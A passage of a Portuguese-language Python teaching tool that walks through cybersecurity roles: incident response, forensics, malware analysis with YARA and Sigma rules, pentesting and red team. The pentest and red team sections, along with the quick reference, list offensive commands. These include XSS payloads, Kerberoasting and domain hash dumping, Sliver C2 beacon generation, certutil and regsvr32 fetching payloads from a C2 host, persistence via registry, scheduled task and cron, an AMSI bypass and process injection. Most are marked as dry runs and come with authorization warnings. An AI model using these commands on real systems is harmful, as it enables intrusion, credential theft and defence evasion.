            warn("Trivy: https://github.com/aquasecurity/trivy/releases ou choco install trivy")
        else:
            warn("Trivy não instalado. Execute: sudo apt install trivy -y")

    # Cenário Real
    scenario_header("IMPLEMENTAÇÃO ZERO TRUST — BANCO ANGOLANO")
    cmd_info("PASSO 1 · Inventário de interfaces de rede")
    run(get_ip_info())
    cmd_info("PASSO 2 · Tabela de rotas")
    run(get_routing_table())
    cmd_info("PASSO 3 · Portas abertas activas")
    run(get_open_ports())
    divider(2)
    pause_menu()

# ─────────────────────────────────────────────
#  ÁREA 03 · RESPOSTA A INCIDENTES
# ─────────────────────────────────────────────
def area_03():
    section_header(3, "RESPOSTA A INCIDENTES", "Incident Response · Contenção · Erradicação · Recuperação")
    platform_info()

    # 3.1 Triage
    subsection("3.1 · TRIAGE — Colecta de Artefactos Voláteis", 3)
    ir_dir = get_ir_dir()
    make_dir(ir_dir)
    cmd_info(f"Directório de artefactos: {ir_dir}")
    success(f"Directório criado: {ir_dir}")

    artifacts = collect_ir_artifacts(ir_dir)
    for i, (artifact_cmd, desc) in enumerate(artifacts, 1):
        cmd_info(f"{i}. {desc}")
        run(artifact_cmd)

    cmd_info("Compactar artefactos")
    ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    archive = path_join(ir_dir, f"artefactos_{ts}.tgz")
    run(archive_evidence(ir_dir, archive))
    cmd_info("Calcular hash de integridade dos artefactos")
    run(hash_file(archive))
    divider(3)

    # 3.2 Contenção
    subsection("3.2 · CONTENÇÃO — Isolamento e Bloqueio", 3)
    cmd_info("Isolamento de sistema comprometido (DRY RUN)")
    for isolation_cmd in isolate_network_dry():
        run(isolation_cmd, dry=True)
    cmd_info("Bloquear domínio malicioso via hosts file")
    run(block_malicious_domain("dominio-malicioso.ru"), dry=True)
    cmd_info("Desactivar conta comprometida")
    for dcmd in disable_user("utilizador_comprometido"):
        run(dcmd, dry=True)
    divider(3)

    # 3.3 Análise de Causa Raiz
    subsection("3.3 · ANÁLISE — Causa Raiz e Timeline Forense", 3)
    cmd_info("Logs de autenticação (últimas 24h)")
    run(get_ssh_logs())
    cmd_info("Ficheiros modificados nas últimas 24h")
    tmp = get_temp_dir()
    run(find_files_modified(tmp, 24))
    cmd_info("Verificar ficheiros com permissões especiais / executáveis suspeitos")
    run(find_suid_files())
    cmd_info("Tarefas agendadas / Cron")
    run(get_cron_tasks())
    cmd_info("Serviços com falha")
    run(get_failed_services())
    divider(3)

    # Cenário Real
    scenario_header("RANSOMWARE LOCKBIT — EMPRESA LUANDA")
    cmd_info("PASSO 1 · Contenção imediata (DRY RUN)")
    for isolation_cmd in isolate_network_dry():
        run(isolation_cmd, dry=True)
    cmd_info("PASSO 2 · Identificar extensão do ataque")
    if IS_WINDOWS:
        run('powershell -Command "Get-ChildItem C:\\ -Recurse -Include *.lockbit,README_RANSOM.txt -ErrorAction SilentlyContinue | Select-Object -First 10 FullName"')
    else:
        run(f"find / -name '*.lockbit' -o -name 'README_RANSOM.txt' {suppress_errors()} | head -10 || echo 'Nenhum ficheiro LockBit encontrado'")
    cmd_info("PASSO 3 · Verificar backups disponíveis")
    if IS_WINDOWS:
        run("wbadmin get versions 2>nul || vssadmin list shadows 2>nul | head -20")
    else:
        run(f"df -h {suppress_errors()} && ls -la /backup/ {suppress_errors()} || echo '/backup não existe'")
    info("PASSO 4 · INACOM Angola — Notificação obrigatória em 72h")
    info("  Contacto: +244 222 323 838 | inacom@inacom.gov.ao")
    divider(3)
    pause_menu()

# ─────────────────────────────────────────────
#  ÁREA 04 · FORENSE DIGITAL
# ─────────────────────────────────────────────
def area_04():
    section_header(4, "FORENSE DIGITAL", "Investigação · Evidências · Cadeia de Custódia · Tribunal")
    platform_info()

    # 4.1 Aquisição Forense
    subsection("4.1 · AQUISIÇÃO FORENSE — Disco e Memória RAM", 4)
    cmd_info("Listar dispositivos/discos disponíveis")
    if IS_WINDOWS:
        run("wmic diskdrive list brief 2>nul")
        run("diskpart /s nul 2>nul || echo Use 'diskpart' interactivo para listar volumes")
    else:
        run(f"lsblk {suppress_errors()}")
        run(f"sudo fdisk -l {suppress_errors()} | grep 'Disk /dev' | head -10")
    cmd_info("Criar imagem forense")
    if IS_WINDOWS:
        cmd_info("FTK Imager (recomendado no Windows) — GUI ou CLI")
        run(r'"C:\Program Files\AccessData\FTK Imager\ftkimager.exe" \\.\PhysicalDrive0 "D:\evidencia_001" --e01 --case-number IR-2025-001', dry=True)
        cmd_info("Alternativa: dd via Cygwin/WSL2")
        run("wsl sudo dd if=/dev/sdb of=/mnt/d/evidencia_001.dd bs=4M status=progress", dry=True)
    else:
        run("sudo dd if=/dev/sdb of=/external/evidencia_001.dd bs=4M conv=noerror,sync status=progress", dry=True)
        run("sudo dcfldd if=/dev/sdb hash=sha256 hashlog=/external/hash.log of=/external/evidencia_001.dd", dry=True)
    cmd_info("Calcular hashes de integridade")
    if IS_WINDOWS:
        run('certutil -hashfile "%SystemRoot%\\System32\\notepad.exe" SHA256 2>nul')
        run('certutil -hashfile "%SystemRoot%\\System32\\notepad.exe" MD5 2>nul')
    else:
        run(f"sha256sum /bin/ls {suppress_errors()} | head -1")
        run(f"md5sum /bin/ls {suppress_errors()} | head -1")
    divider(4)

    # 4.2 Análise de Disco
    subsection("4.2 · THE SLEUTH KIT / AUTOPSY — Análise de Disco", 4)
    if IS_WINDOWS:
        cmd_info("Autopsy GUI para Windows — download em:")
        info("https://www.autopsy.com/download/")
        cmd_info("Verificar se Autopsy CLI está disponível")
        run(r'"C:\Program Files\Autopsy\bin\autopsy.exe" --help 2>nul || echo Autopsy nao encontrado')
    else:
        run("sudo apt install sleuthkit -y", dry=True)
        if check_tool("fls"):
            run(f"fls -r -d /tmp/test.img {suppress_errors()} | head -20 || echo 'TSK disponível — forneça imagem'")
        else:
            warn("sleuthkit não instalado. Execute: sudo apt install sleuthkit -y")
    divider(4)

    # 4.3 Volatility 3
    subsection("4.3 · VOLATILITY 3 — Análise de Memória RAM", 4)
    python_exe = "python" if IS_WINDOWS else "python3"
    cmd_info("Instalar Volatility 3")
    run(f"git clone https://github.com/volatilityfoundation/volatility3 \"{path_join(get_temp_dir(), 'volatility3')}\" {suppress_errors()}", dry=True)
    vol_path = path_join(get_temp_dir(), "volatility3", "vol.py")
    if os.path.exists(vol_path):
        dump = path_join(get_temp_dir(), "ram_dump.dmp")
        run(f'{python_exe} "{vol_path}" -f "{dump}" windows.pslist {suppress_errors()} | head -20', dry=True)
        run(f'{python_exe} "{vol_path}" -f "{dump}" windows.malfind {suppress_errors()} | head -20', dry=True)
        run(f'{python_exe} "{vol_path}" -f "{dump}" windows.hashdump {suppress_errors()} | head -20', dry=True)
        run(f'{python_exe} "{vol_path}" -f "{dump}" windows.cmdline {suppress_errors()} | head -20', dry=True)
    else:
        warn(f"Volatility 3 não encontrado. Clone para: {path_join(get_temp_dir(), 'volatility3')}")
    divider(4)

    # 4.4 Forense Móvel
    subsection("4.4 · FORENSE MÓVEL — Android e SQLite", 4)
    cmd_info("Verificar dispositivos Android conectados (ADB)")
    if check_tool("adb"):
        run("adb devices")
        run(f"adb backup -apk -all -shared -f \"{path_join(get_temp_dir(), 'backup_aofr.ab')}\" {suppress_errors()}", dry=True)
        run(f"adb pull /sdcard/WhatsApp/ \"{path_join(get_temp_dir(), 'whatsapp_backup')}\" {suppress_errors()}", dry=True)
        run(f"adb shell pm list packages {suppress_errors()} | head -20")
    else:
        if IS_WINDOWS:
            warn("ADB não encontrado. Instale: https://developer.android.com/studio/releases/platform-tools")
        else:
            warn("ADB não encontrado. Execute: sudo apt install android-tools-adb -y")

    # Cenário Real
    scenario_header("FRAUDE BANCÁRIA BIC — INVESTIGAÇÃO FORENSE")
    cmd_info("PASSO 1 · Calcular hash ANTES da aquisição (cadeia de custódia)")
    backup_ab = path_join(get_temp_dir(), "backup_aofr.ab")
    if os.path.exists(backup_ab):
        run(hash_file(backup_ab))
    else:
        warn("Ficheiro backup_aofr.ab não disponível")
    cmd_info("PASSO 2 · Análise SQLite WhatsApp")
    sqlite_db = path_join(get_temp_dir(), "msgstore.db")
    if check_tool("sqlite3"):
        run(f'sqlite3 "{sqlite_db}" "SELECT datetime(timestamp/1000,\'unixepoch\'),data FROM messages WHERE data LIKE \'%AOA%\' LIMIT 20;" {suppress_errors()} || echo Base de dados nao disponivel')
    else:
        warn("sqlite3 não encontrado. Instale: https://www.sqlite.org/download.html" if IS_WINDOWS else "sudo apt install sqlite3 -y")
    cmd_info("PASSO 3 · Relatório de integridade para tribunal")
    now = datetime.datetime.now().isoformat()
    info(f"Evidência adquirida em: {now}")
    info("Analista: Alfredo Ociola Francisco Romano | AOFR TECH")
    divider(4)
    pause_menu()

# ─────────────────────────────────────────────
#  ÁREA 05 · ANALISTA DE MALWARE
# ─────────────────────────────────────────────
def area_05():
    section_header(5, "ANALISTA DE MALWARE", "Engenharia Reversa · Sandboxing · IOCs · Yara Rules")
    platform_info()

    # 5.1 Análise Estática
    subsection("5.1 · ANÁLISE ESTÁTICA — Ficheiros Suspeitos", 5)
    SAMPLE = path_join(get_temp_dir(), "sample_test.bin")
    python_exe = "python" if IS_WINDOWS else "python3"

    # Criar ficheiro de teste inofensivo cross-platform
    try:
        with open(SAMPLE, "w") as f:
            f.write("AOFR TECH TEST SAMPLE - NOT MALWARE")
        success(f"Ficheiro de teste criado: {SAMPLE}")
    except Exception as e:
        error(f"Não foi possível criar ficheiro de teste: {e}")

    cmd_info(f"Calcular hashes: {SAMPLE}")
    run(hash_file(SAMPLE))
    run(md5_file(SAMPLE))

    cmd_info("Extrair strings do ficheiro (cross-platform via Python)")
    run(f'{python_exe} -c "data=open(\'{SAMPLE}\',\'rb\').read(); strings=[]; i=0; [strings.append(b\'\'.join(data[i:i+8]).decode(\'ascii\',\'ignore\')) for i in range(len(data)-8) if all(32<=data[j]<127 for j in range(i,i+8))]; print(chr(10).join(set(strings[:30])))"')

    cmd_info("Verificar com strings (se disponível)")
    if check_tool("strings"):
        run(f'strings "{SAMPLE}" | head -30')
    elif IS_WINDOWS:
        run(f'findstr /P "http https cmd powershell" "{SAMPLE}" 2>nul || echo strings.exe nao disponivel (instale Sysinternals)')
    else:
        warn("strings não disponível")

    cmd_info("Verificar hash no VirusTotal (API)")
    run(f'curl -s "https://www.virustotal.com/api/v3/files/HASH_AQUI" -H "x-apikey: SEU_API_KEY"', dry=True)
    divider(5)

    # 5.2 Análise Dinâmica
    subsection("5.2 · ANÁLISE DINÂMICA — Sandbox e Monitorização", 5)
    warn("NUNCA execute malware fora de VM/sandbox isolada!")
    cmd_info("Submeter amostra para análise ANY.RUN")
    run('curl -X POST "https://api.any.run/v1/analysis" -H "Authorization: API-Key SEU_KEY" -F "file=@sample.exe"', dry=True)
    cmd_info("Capturar tráfego de rede durante análise")
    if IS_WINDOWS:
        if check_tool("tshark"):
            capture = path_join(get_temp_dir(), "malware_traffic_aofr.pcap")
            run(f'tshark -i 1 -a duration:10 -w "{capture}" {suppress_errors()}', dry=True)
        else:
            warn("tshark não encontrado. Instale Wireshark: https://www.wireshark.org/download.html")
    else:
        if check_tool("tcpdump"):
            capture = path_join(get_temp_dir(), "malware_traffic_aofr.pcap")
            run(f"sudo tcpdump -i lo -c 20 -w {capture} {suppress_errors()} &")
            time.sleep(2)
            run(f"sudo pkill tcpdump {suppress_errors()}")
        else:
            warn("tcpdump não disponível")
    divider(5)

    # 5.3 Regras YARA
    subsection("5.3 · YARA + SIGMA — Regras de Detecção", 5)
    YARA_FILE = path_join(get_temp_dir(), "lockbit_aofr.yar")
    SIGMA_FILE = path_join(get_temp_dir(), "lockbit_sigma_aofr.yml")
    cmd_info(f"Criar regra YARA: {YARA_FILE}")
    yara_rule = '''rule LockBit_Ransomware_Angola {
    meta:
        description = "Detecta variante LockBit encontrada em Angola 2025"
        author      = "SOC Angola - AOFR TECH"
        date        = "2025-01-01"
        severity    = "critical"
    strings:
        $str1 = "LockBit" nocase
        $str2 = ".lockbit" nocase
        $str3 = "All your files are encrypted" nocase
        $str4 = { 4D 5A 90 00 03 00 00 00 }
        $str5 = "README_RANSOM.txt" nocase
        $c2_ip = "91.108.4.0"
    condition:
        uint16(0) == 0x5A4D and 3 of ($str*) or $c2_ip
}'''
    try:
        with open(YARA_FILE, "w") as f:
            f.write(yara_rule)
        success(f"Regra YARA guardada em {YARA_FILE}")
    except Exception as e:
        error(f"Não foi possível criar regra YARA: {e}")

    if check_tool("yara"):
        tmp = get_temp_dir()
        run(f'yara "{YARA_FILE}" "{tmp}" -r {suppress_errors()} | head -20 || echo "Nenhuma detecção (sistema limpo)"')
    else:
        if IS_WINDOWS:
            warn("YARA não encontrado. Instale: https://github.com/VirusTotal/yara/releases ou choco install yara")
        else:
            warn("YARA não instalado. Execute: sudo apt install yara -y")

    sigma_rule = '''title: LockBit Ransomware Activity - AOFR TECH
status: experimental
description: Detecta actividade do LockBit em logs Windows - Angola SOC
author: Alfredo Ociola Francisco Romano
logsource:
    category: process_creation
    product: windows
detection:
    selection:
        CommandLine|contains:
            - "vssadmin delete shadows"
            - "bcdedit /set recoveryenabled No"
            - "wbadmin delete catalog"
    condition: selection
level: critical
'''
    try:
        with open(SIGMA_FILE, "w") as f:
            f.write(sigma_rule)
        success(f"Regra Sigma guardada em {SIGMA_FILE}")
    except Exception as e:
        error(f"Não foi possível criar regra Sigma: {e}")

    # Cenário Real
    scenario_header("RANSOMWARE EMPRESA LUANDA — IDENTIFICAÇÃO E IOCs")
    cmd_info("PASSO 1 · Hash e pesquisa inicial")
    run(hash_file(SAMPLE))
    cmd_info("PASSO 2 · Análise estática rápida — strings suspeitas")
    if check_tool("strings"):
        run(f'strings "{SAMPLE}" | grep -iE "http|[.]ru|[.]cn|C2|command" | head -10')
    cmd_info("PASSO 3 · Submeter ao ANY.RUN via API")
    run('curl -X POST "https://api.any.run/v1/analysis" -H "Authorization: API-Key SEU_KEY" -F "file=@ficheiro_suspeito.exe"', dry=True)
    divider(5)
    pause_menu()

# ─────────────────────────────────────────────
#  ÁREA 06 · PEN TESTER
# ─────────────────────────────────────────────
def area_06():
    section_header(6, "TESTADOR DE PENETRAÇÃO", "Ethical Hacking · OWASP · Bug Bounty")
    platform_info()

    # 6.1 Recon OSINT
    subsection("6.1 · RECON — OSINT e Reconhecimento Passivo", 6)
    DOMAIN = "exemplo.ao"
    cmd_info(f"DNS Reconnaissance: {DOMAIN}")
    if check_tool("nslookup"):
        run(f"nslookup {DOMAIN}")
        run(f"nslookup -type=MX {DOMAIN}")
        run(f"nslookup -type=TXT {DOMAIN}")
    if check_tool("dig"):
        run(f"dig {DOMAIN} ANY +noall +answer {suppress_errors()} | head -10")
    elif IS_WINDOWS:
        run(f"Resolve-DnsName {DOMAIN} -Type ANY 2>nul | Select-Object -First 10", dry=False)
    cmd_info("theHarvester — emails, subdomínios")
    if check_tool("theHarvester"):
        osint_output = path_join(get_temp_dir(), "osint_aofr.html")
        run(f'theHarvester -d {DOMAIN} -b google,bing -l 100 -f "{osint_output}" {suppress_errors()} | tail -20')
    else:
        if IS_WINDOWS:
            warn("theHarvester: pip install theHarvester ou use Kali WSL2")
        else:
            warn("theHarvester não instalado. Execute: sudo apt install theharvester -y")
    divider(6)

    # 6.2 Nmap
    subsection("6.2 · NMAP — Enumeração Profissional", 6)
    TARGET = "127.0.0.1"
    cmd_info(f"Nmap — scan: {TARGET}")
    if check_tool("nmap"):
        nmap_out = path_join(get_temp_dir(), "nmap_aofr.txt")
        run(f'nmap -sn {TARGET} {suppress_errors()} | head -20')
        run(f'nmap -sV --top-ports 100 -T4 {TARGET} -oN "{nmap_out}" {suppress_errors()} | head -30')
        run(f'nmap -sV --script=banner,http-title {TARGET} {suppress_errors()} | head -30')
    else:
        if IS_WINDOWS:
            warn("nmap não encontrado. Instale: https://nmap.org/download.html ou winget install nmap")
        else:
            warn("nmap não instalado. Execute: sudo apt install nmap -y")
    cmd_info("gobuster / ffuf — descoberta de directórios")
    if check_tool("gobuster"):
        if IS_WINDOWS:
            wordlist = path_join(os.environ.get("PROGRAMFILES", "C:\\Program Files"), "gobuster", "wordlists", "common.txt")
        else:
            wordlist = "/usr/share/wordlists/dirb/common.txt"
        if os.path.exists(wordlist):
            run(f'gobuster dir -u http://{TARGET} -w "{wordlist}" -x php,html,txt -t 20 {suppress_errors()} | head -20')
        else:
            warn(f"Wordlist não encontrada. Use SecLists: https://github.com/danielmiessler/SecLists")
    divider(6)

    # 6.3 Web Pentesting
    subsection("6.3 · WEB PENTESTING — OWASP TOP 10", 6)
    cmd_info("SQLmap — SQL Injection automatizado")
    if check_tool("sqlmap"):
        run(f"sqlmap -u 'http://{TARGET}/produto?id=1' --dbs --batch --level=1 --risk=1 {suppress_errors()} | tail -15")
    else:
        warn("sqlmap não instalado. Execute: pip install sqlmap" if IS_WINDOWS else "sudo apt install sqlmap -y")

    cmd_info("Payloads XSS para teste manual")
    xss_payloads = [
        '<script>alert("XSS-AOFR")</script>',
        '"><img src=x onerror=alert(1)>',
        '<svg onload=alert(document.domain)>',
    ]
    for p in xss_payloads:
        info(f"Payload: {p}")

    cmd_info("Testar JWT — decodificar sem verificar assinatura")
    python_exe = "python" if IS_WINDOWS else "python3"
    TOKEN = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkFPRlIgVEVDSCIsImlhdCI6MTUxNjIzOTAyMn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
    try:
        import base64, json
        parts = TOKEN.split('.')
        header  = json.loads(base64.b64decode(parts[0] + '=='))
        payload = json.loads(base64.b64decode(parts[1] + '=='))
        success(f"JWT Header: {header}")
        success(f"JWT Payload: {payload}")
    except Exception as e:
        error(f"Erro ao decodificar JWT: {e}")
    divider(6)

    # 6.4 Active Directory
    subsection("6.4 · ACTIVE DIRECTORY — Kerberoasting, BloodHound, Responder", 6)
    cmd_info("Kerberoasting — extrair tickets de serviço")
    if check_tool("impacket-GetUserSPNs"):
        run("impacket-GetUserSPNs empresa.ao/utilizador:password -dc-ip 192.168.1.10 -request {suppress_errors()} | head -20", dry=True)
    elif IS_WINDOWS and check_tool("Rubeus.exe"):
        run("Rubeus.exe kerberoast /outfile:kerb_hashes.txt", dry=True)
    else:
        warn("impacket não instalado. Execute: pip install impacket" if IS_WINDOWS else "sudo apt install impacket-scripts -y")

    # Cenário Real
    scenario_header("PEN TEST API — FINTECH ANGOLANA")
    cmd_info("PASSO 1 · Enumeração de endpoints")
    if check_tool("ffuf"):
        run("ffuf -u https://api.fintech.ao/FUZZ -w wordlist.txt -mc 200,201,301 {suppress_errors()} | head -20", dry=True)
    cmd_info("PASSO 2 · Testar IDOR")
    run("curl -s https://api.fintech.ao/users/1001/balance -H 'Authorization: Bearer TOKEN'", dry=True)
    run("curl -s https://api.fintech.ao/users/1002/balance -H 'Authorization: Bearer TOKEN'", dry=True)
    cmd_info("PASSO 3 · SQL Injection na API")
    run("sqlmap -u 'https://api.fintech.ao/transactions?id=1' -H 'Authorization: Bearer TOKEN' --batch --dbs", dry=True)
    divider(6)
    pause_menu()

# ─────────────────────────────────────────────
#  ÁREA 07 · RED TEAM
# ─────────────────────────────────────────────
def area_07():
    section_header(7, "OPERADOR DE RED TEAM", "APT Simulation · C2 · Social Engineering · Purple Team")
    platform_info()

    # 7.1 Sliver C2
    subsection("7.1 · SLIVER C2 — Configuração e Operação", 7)
    warn("APENAS para operações Red Team com autorização escrita!")
    cmd_info("Instalar Sliver C2 Framework")
    if IS_WINDOWS:
        run("Invoke-WebRequest -Uri https://github.com/BishopFox/sliver/releases/latest/download/sliver-server_windows.exe -OutFile sliver-server.exe", dry=True)
        run(".\\sliver-server.exe unpack", dry=True)
    else:
        run("curl https://sliver.sh/install | sudo bash", dry=True)
        run("sudo sliver-server &", dry=True)
    cmd_info("Gerar implant beacon HTTPS")
    run("generate beacon --http https://c2.redteam.ao:443 --os windows --arch amd64 --name beacon_banco", dry=True)
    run("generate beacon --mtls c2.redteam.ao:8888 --os windows --arch amd64 --format exe", dry=True)
    divider(7)

    # 7.2 Post-Exploitation
    subsection("7.2 · POST-EXPLOITATION — Movimento Lateral", 7)
    cmd_info("BloodHound — mapear AD")
    if check_tool("bloodhound-python"):
        run("bloodhound-python -u utilizador -p password -d empresa.ao -c All --zip {suppress_errors()}", dry=True)
    else:
        warn("bloodhound-python não instalado. Execute: pip install bloodhound" if IS_WINDOWS else "pip3 install bloodhound")
    cmd_info("CrackMapExec — enumerar rede")
    if check_tool("crackmapexec") or check_tool("cme"):
        run("crackmapexec smb 192.168.1.0/24 {suppress_errors()}", dry=True)
    else:
        warn("CrackMapExec: pip install crackmapexec" if IS_WINDOWS else "sudo apt install crackmapexec -y")
    cmd_info("impacket — dump de hashes")
    run("impacket-secretsdump empresa.ao/admin:password@192.168.1.10 {suppress_errors()}", dry=True)
    divider(7)

    # 7.3 Phishing
    subsection("7.3 · GOPHISH — Phishing e Awareness", 7)
    warn("APENAS para campanhas de phishing autorizadas (Red Team / Awareness)!")
    cmd_info("GoPhish — compatível com Windows e Linux")
    if IS_WINDOWS:
        run("Invoke-WebRequest -Uri https://github.com/gophish/gophish/releases/download/v0.12.1/gophish-v0.12.1-windows-64bit.zip -OutFile gophish.zip", dry=True)
        run("Expand-Archive gophish.zip -DestinationPath gophish\\", dry=True)
        run(".\\gophish\\gophish.exe", dry=True)
    else:
        run(f"wget https://github.com/gophish/gophish/releases/download/v0.12.1/gophish-v0.12.1-linux-64bit.zip -O {path_join(get_temp_dir(), 'gophish.zip')} {suppress_errors()}", dry=True)
        run(f"unzip {path_join(get_temp_dir(), 'gophish.zip')} -d {path_join(get_temp_dir(), 'gophish')} {suppress_errors()} && chmod +x {path_join(get_temp_dir(), 'gophish', 'gophish')}", dry=True)
    divider(7)

    # 7.4 Evasão EDR
    subsection("7.4 · EVASÃO EDR — LOLBins, Persistência, Process Injection", 7)
    warn("APENAS em ambientes de teste/laboratório com autorização!")
    cmd_info("LOLBins Windows — certutil (download e decode)")
    run(f"certutil.exe -urlcache -f http://c2.red.ao/payload.b64 \"{path_join(get_temp_dir(), 'payload.b64')}\"", dry=True)
    cmd_info("LOLBins — execução via regsvr32")
    run("regsvr32 /s /n /u /i:http://c2.red.ao/payload.sct scrobj.dll", dry=True)
    cmd_info("Persistência — Registry Run Key (Windows)")
    run('reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v Updater /t REG_SZ /d "C:\\ProgramData\\updater.exe" /f', dry=True)
    cmd_info("Persistência — Scheduled Task (cross-platform)")
    if IS_WINDOWS:
        run('schtasks /create /tn "WindowsUpdate" /tr "C:\\ProgramData\\updater.exe" /sc onlogon /ru SYSTEM /f', dry=True)
    else:
        run("(crontab -l 2>/dev/null; echo '@reboot /tmp/updater.sh') | crontab -", dry=True)
    cmd_info("AMSI Bypass PowerShell (Windows)")
    info('[Ref].Assembly.GetType("System.Management.Automation.AmsiUtils")')
    info('.GetField("amsiInitFailed","NonPublic,Static").SetValue($null,$true)')
    if not IS_WINDOWS:
        cmd_info("Process Injection Linux (GDB)")
        run("sudo gdb -p $(pgrep apache2 | head -1) -batch -ex \"call (void*)mmap(0,4096,7,34,-1,0)\" -ex \"quit\"", dry=True)
    divider(7)

    # Cenário Real
    scenario_header("RED TEAM OPERATION — BANCO ANGOLANO (8 SEMANAS)")
    cmd_info("SEMANA 1-2 · OSINT Profundo")
    if check_tool("theHarvester"):
        run(f"theHarvester -d banco.ao -b all -l 500 -f \"{path_join(get_temp_dir(), 'osint_banco_aofr.html')}\" {suppress_errors()}", dry=True)
    cmd_info("SEMANA 4 · Enumeração AD com BloodHound")
    run("bloodhound-python -u comprometido -p hash -d banco.ao -c All --hashes {suppress_errors()}", dry=True)
    cmd_info("SEMANA 5 · Kerberoasting + Hashcat")
    run(f"impacket-GetUserSPNs banco.ao/user:pass -dc-ip 192.168.1.1 -request -outputfile \"{path_join(get_temp_dir(), 'kerb_banco.txt')}\" {suppress_errors()}", dry=True)
    cmd_info("SEMANA 8 · Relatório Executivo")
    info("Criticidade: CRÍTICO — Acesso total ao sistema bancário core")
    info("Blue Team não detectou comprometimento por 6 semanas")
    info("Recomendações: MFA universal, AD hardening, SIEM tuning")
    divider(7)
    pause_menu()

# ─────────────────────────────────────────────
#  REFERÊNCIA RÁPIDA
# ─────────────────────────────────────────────
def quick_reference():
    section_header(0, "REFERÊNCIA RÁPIDA", "Comandos Essenciais — AOFR TECH · Cross-Platform")
    platform_info()

    tables = {
        "REDE E SCAN": [
            ("nmap -sS -sV -sC -O -p- TARGET",                           "Scan completo profissional"),
            ("nmap --script vuln TARGET",                                  "Scan de vulnerabilidades NSE"),
            ("masscan -p1-65535 TARGET --rate=10000",                     "Scan rápido de portas"),
            ("netstat -ano" if IS_WINDOWS else "ss -tulpn | grep LISTEN", "Portas abertas localmente"),
            ("tshark -r captura.pcap -Y http -T fields -e http.host",     "Filtrar HTTP no pcap"),
        ],
        "PASSWORDS E CREDENCIAIS": [
            ("hashcat -m 1000 hashes.txt rockyou.txt",    "Quebrar hashes NTLM"),
            ("hashcat -m 13100 kerb_hashes.txt rockyou.txt", "Quebrar Kerberoast"),
            ("john --wordlist=rockyou.txt hashes.txt",    "John The Ripper"),
            ("hydra -l admin -P rockyou.txt ssh://IP",    "Brute force SSH"),
        ],
        "EXPLORAÇÃO": [
            ("msfconsole",                                       "Iniciar Metasploit Framework"),
            ("msfvenom -p windows/x64/meterpreter/reverse_tcp ...", "Gerar payload Windows"),
            ("sqlmap -u 'URL?id=1' --dbs --batch",               "SQL Injection automatizado"),
            ("searchsploit 'apache 2.4'",                        "Pesquisar exploits locais"),
        ],
        "FORENSE E IR": [
            ("certutil -hashfile file.exe SHA256" if IS_WINDOWS else "sha256sum ficheiro.img", "Hash SHA-256"),
            ("strings ficheiro | findstr http" if IS_WINDOWS else "strings ficheiro | grep -E 'http|password'", "Extrair strings suspeitas"),
            ("Get-FileHash file.exe" if IS_WINDOWS else "file ficheiro_desconhecido",  "Identificar ficheiro"),
            ("exiftool foto.jpg",                                 "Extrair metadados EXIF"),
            ("vol.py -f ram.dump windows.pslist",                 "Listar processos em dump RAM"),
        ],
        "ACTIVE DIRECTORY": [
            ("bloodhound-python -u user -p pass -d dom.ao -c All", "Recolher dados AD BloodHound"),
            ("impacket-GetUserSPNs dom.ao/user:pass -dc-ip IP -request", "Kerberoasting"),
            ("impacket-GetNPUsers dom.ao/ -usersfile users.txt -no-pass", "AS-REP Roasting"),
            ("impacket-secretsdump dom.ao/admin:pass@IP",         "Dump de hashes do domínio"),
            ("crackmapexec smb 192.168.1.0/24 -u user -p pass",   "Verificar credenciais na rede"),
        ],
        "WINDOWS ESPECÍFICO": [
            ("Get-EventLog -LogName Security -Newest 50",          "Logs de segurança Windows"),
            ("netsh advfirewall show allprofiles",                  "Estado do Firewall Windows"),
            ("reg query HKLM\\SAM /s",                             "Consultar registo SAM"),
            ("schtasks /query /fo LIST /v",                        "Listar tarefas agendadas"),
            ("wmic process list full",                              "Processos detalhados WMIC"),
            ("powershell Get-NetTCPConnection | Where State -eq Listen", "Portas em escuta (PS)"),
        ] if IS_WINDOWS else [],
    }

    for cat, cmds in tables.items():
        if not cmds:
            continue
        color = (C.CYAN if "REDE" in cat else C.ORANGE if "PASSWORD" in cat
                 else C.RED if "EXPLOR" in cat else C.PURPLE if "FORENSE" in cat
                 else C.YELLOW if "ACTIVE" in cat else C.GREEN)
        print()
        print(color + C.BOLD + f"  ▌ {cat}" + C.RESET)
        print(C.LINE + "  " + "─" * 90 + C.RESET)
        for cmd_str, desc in cmds:
            print(f"  {C.GREEN}{cmd_str:<52}{C.RESET}  {C.DIM}{desc}{C.RESET}")
        print()

    pause_menu()

# ─────────────────────────────────────────────
#  MENU PRINCIPAL
# ─────────────────────────────────────────────
def menu():
    areas = [
        (1, "ANALISTA DE SEGURANÇA",      "Blue Team · SIEM · Threat Intel",           C.CYAN),
        (2, "ENGENHEIRO DE SEGURANÇA",    "Firewall · VPN · DevSecOps · Hardening",    C.ORANGE),
        (3, "RESPOSTA A INCIDENTES",      "IR · Contenção · Erradicação · Recuperação", C.GREEN),
        (4, "FORENSE DIGITAL",            "Evidências · Cadeia de Custódia · Tribunal", C.PURPLE),
        (5, "ANALISTA DE MALWARE",        "Engenharia Reversa · YARA · Sandbox",        C.RED),
        (6, "TESTADOR DE PENETRAÇÃO",     "Ethical Hacking · OWASP · Bug Bounty",      C.YELLOW),
        (7, "OPERADOR DE RED TEAM",       "APT Simulation · C2 · Social Engineering",  C.PINK),
        (8, "REFERÊNCIA RÁPIDA",          "Todos os comandos essenciais",               C.WHITE),
        (0, "SAIR",                       "",                                           C.DIM),
    ]

    while True:
        banner()
        w = shutil.get_terminal_size((100, 30)).columns
        plat = "Windows" if IS_WINDOWS else ("macOS" if IS_MACOS else "Linux")
        print(C.BOLD + C.WHITE + f"  SELECCIONE UMA ÁREA  [{plat}]:" + C.RESET)
        print()
        for num, title, sub, color in areas:
            badge = f"[{num:02d}]" if num > 0 else "[ 0]"
            print(f"  {color}{C.BOLD}{badge}{C.RESET}  {color}{title:<34}{C.RESET}  {C.DIM}{sub}{C.RESET}")
        print()
        print(C.CYAN + "═" * w + C.RESET)
        choice = input(C.CYAN + "  aofr@tech:~$ " + C.RESET).strip()

        fn_map = {
            "1": area_01, "2": area_02, "3": area_03, "4": area_04,
            "5": area_05, "6": area_06, "7": area_07, "8": quick_reference,
        }

        if choice == "0":
            print()
            print(C.ORANGE + C.BOLD + "  AOFR TECH · Atitude · Orientação · Força · Resultado" + C.RESET)
